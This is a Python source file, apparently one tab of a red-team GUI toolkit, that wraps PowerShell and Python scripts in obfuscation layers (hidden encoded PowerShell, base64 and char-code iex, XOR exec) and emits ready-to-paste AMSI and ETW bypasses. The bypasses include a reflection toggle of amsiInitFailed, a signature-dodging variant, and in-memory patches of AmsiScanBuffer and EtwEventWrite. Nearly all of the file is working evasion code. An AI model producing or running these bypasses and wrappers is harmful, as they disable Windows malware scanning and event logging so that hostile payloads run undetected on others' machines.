"""Evasion: script obfuscation and AMSI / ETW bypass snippet generator."""

import base64
from tkinter import ttk

from utils import BaseTab

TYPES = ["powershell-enc", "powershell-b64iex", "powershell-char",
         "python-b64", "python-xor"]

BYPASSES = {
    "amsi-init": (
        "# AMSI - set amsiInitFailed via reflection\n"
        "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"
        ".GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"
    ),
    "amsi-char": (
        "# AMSI - char-concatenated to dodge string signatures\n"
        "$a=[Ref].Assembly.GetType(('System.Management.Automation.'+[char]65+"
        "'msiUtils'));$b=$a.GetField(('amsi'+[char]73+'nitFailed'),"
        "'NonPublic,Static');$b.SetValue($null,$true)"
    ),
    "amsi-patch": (
        "# AMSI - patch AmsiScanBuffer to return E_INVALIDARG\n"
        "Add-Type -TypeDefinition @\"\n"
        "using System;\nusing System.Runtime.InteropServices;\n"
        "public class P{\n"
        " [DllImport(\"kernel32\")] public static extern IntPtr GetProcAddress(IntPtr h,string p);\n"
        " [DllImport(\"kernel32\")] public static extern IntPtr LoadLibrary(string n);\n"
        " [DllImport(\"kernel32\")] public static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint n,out uint o);\n"
        " public static void Patch(){\n"
        "  IntPtr lib=LoadLibrary(\"amsi.dll\");\n"
        "  IntPtr addr=GetProcAddress(lib,\"AmsiScanBuffer\");\n"
        "  uint old; byte[] patch={0xB8,0x57,0x00,0x07,0x80,0xC3};\n"
        "  VirtualProtect(addr,(UIntPtr)patch.Length,0x40,out old);\n"
        "  Marshal.Copy(patch,0,addr,patch.Length);}}\n"
        "\"@\n[P]::Patch()"
    ),
    "etw-patch": (
        "# ETW - patch EtwEventWrite to ret\n"
        "Add-Type -TypeDefinition @\"\n"
        "using System;\nusing System.Runtime.InteropServices;\n"
        "public class E{\n"
        " [DllImport(\"kernel32\")] public static extern IntPtr GetProcAddress(IntPtr h,string p);\n"
        " [DllImport(\"kernel32\")] public static extern IntPtr LoadLibrary(string n);\n"
        " [DllImport(\"kernel32\")] public static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint n,out uint o);\n"
        " public static void Patch(){\n"
        "  IntPtr lib=LoadLibrary(\"ntdll.dll\");\n"
        "  IntPtr addr=GetProcAddress(lib,\"EtwEventWrite\");\n"
        "  uint old; byte[] patch={0xC3};\n"
        "  VirtualProtect(addr,(UIntPtr)1,0x40,out old);\n"
        "  Marshal.Copy(patch,0,addr,1);}}\n"
        "\"@\n[E]::Patch()"
    ),
}


def ps_enc(script: str) -> str:
    b64 = base64.b64encode(script.encode("utf-16-le")).decode()
    return f"powershell -NoP -NonI -W Hidden -Enc {b64}"


def ps_b64iex(script: str) -> str:
    b64 = base64.b64encode(script.encode()).decode()
    return ("iex ([Text.Encoding]::UTF8.GetString("
            f"[Convert]::FromBase64String('{b64}')))")


def ps_char(script: str) -> str:
    codes = ",".join(str(b) for b in script.encode("utf-8"))
    return f"$x=-join([char[]]({codes}));iex $x"


def py_b64(script: str) -> str:
    b64 = base64.b64encode(script.encode()).decode()
    return f"import base64\nexec(base64.b64decode('{b64}'))"


def py_xor(script: str, key: int = 0x5A) -> str:
    enc = bytes(b ^ key for b in script.encode())
    b64 = base64.b64encode(enc).decode()
    return (f"import base64\nexec(bytes(c^{key} for c in "
            f"base64.b64decode('{b64}')))")


def obfuscate(kind: str, script: str) -> str:
    if kind == "powershell-enc":
        return ps_enc(script)
    if kind == "powershell-b64iex":
        return ps_b64iex(script)
    if kind == "powershell-char":
        return ps_char(script)
    if kind == "python-b64":
        return py_b64(script)
    if kind == "python-xor":
        return py_xor(script)
    return script


class EvasionTab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "Obfuscation & AMSI",
                         "Obfuscate PowerShell / Python payloads (base64, char-code, "
                         "XOR) and generate AMSI / ETW bypass snippets. Standard "
                         "red-team evasion for authorized engagements.")

        self.add_input(10)
        self.input.insert("1.0", "Write-Host 'payload here'")

        self.kind = ttk.Combobox(self.controls, values=TYPES, width=20, state="readonly")
        self.kind.set("powershell-enc")
        self.kind.pack(side="left", padx=(0, 6))
        self.button("Obfuscate", self.do_obfuscate)

        row2 = ttk.Frame(self)
        row2.pack(fill="x", pady=(0, 6), before=self.output)
        ttk.Label(row2, text="bypass").pack(side="left", padx=(0, 4))
        self.bypass = ttk.Combobox(row2, values=list(BYPASSES), width=14,
                                   state="readonly")
        self.bypass.set("amsi-init")
        self.bypass.pack(side="left", padx=(0, 6))
        ttk.Button(row2, text="Generate Bypass", command=self.do_bypass).pack(
            side="left", padx=(0, 6))
        ttk.Button(row2, text="Copy Output", command=self.do_copy).pack(side="left")
        ttk.Button(row2, text="Clear", command=self.clear).pack(side="left", padx=(6, 0))

        self.last = ""
        self.log("[evasion] put a script up top, pick an obfuscation type, "
                 "or generate an AMSI/ETW bypass snippet below.")

    def _script(self) -> str:
        return self.input.get("1.0", "end").rstrip("\n")

    def do_obfuscate(self):
        src = self._script()
        if not src.strip():
            self.log("[!] script is empty")
            return
        out = obfuscate(self.kind.get(), src)
        self.last = out
        self.log(f"[{self.kind.get()}]\n{out}\n")

    def do_bypass(self):
        out = BYPASSES[self.bypass.get()]
        self.last = out
        self.log(f"[{self.bypass.get()}]\n{out}\n")

    def do_copy(self):
        if not self.last:
            self.log("[!] generate something first")
            return
        self.clipboard_clear()
        self.clipboard_append(self.last)
        self.log("[+] output copied")
